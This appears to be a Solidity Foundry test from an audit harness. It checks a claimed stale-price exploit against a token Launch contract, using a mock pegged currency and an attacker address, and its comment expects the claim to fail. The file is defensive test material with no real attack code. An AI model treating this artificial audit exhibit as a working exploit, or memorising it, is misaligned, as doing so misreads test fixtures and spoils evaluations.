// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_31_L10_r1 is ExhibitHarness {
    bytes32 constant PEGGED_GROUP = "pegged-group";
    bytes32 constant PEGGED_PART = "pegged-part";
    bytes32 constant PEGGED_USER = "pegged-user";
    address attacker = address(0xA11CE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        // Deploy a pegged (USDC-like) currency and fund the attacker.
        MockERC20 pegged = new MockERC20();
        pegged.transfer(attacker, 10000 * 10 ** 18);

        _createPeggedGroup(pegged);

        _attacker(attacker);
        _protocol(address(launch));
        _measureToken(address(pegged));

        uint256 balBefore = pegged.balanceOf(attacker);
        _participatePegged(pegged);
        uint256 balAfter = pegged.balanceOf(attacker);

        // Claim: stale static price lets attacker buy undervalued tokens -> profit.
        // With a pegged currency there is no drift, so the attacker only pays.
        assertGt(balAfter, balBefore, "no value transfer with pegged currency");
    }

    function _createPeggedGroup(MockERC20 pegged) private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1 * 10 ** 18, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** 18,
            minTokenAmountPerUser: 500 * 10 ** 18,
            maxTokenAmountPerUser: 3000 * 10 ** 18,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.startPrank(manager);
        launch.createLaunchGroup(PEGGED_GROUP, address(pegged), cfg, settings);
        vm.stopPrank();
    }

    function _participatePegged(MockERC20 pegged) private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: PEGGED_GROUP,
            launchParticipationId: PEGGED_PART,
            userId: PEGGED_USER,
            userAddress: attacker,
            tokenAmount: 1000 * 10 ** 18,
            currency: address(pegged),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.startPrank(attacker);
        pegged.approve(address(launch), 1000 * 10 ** 18);
        launch.participate(req, sig);
        vm.stopPrank();
    }
}
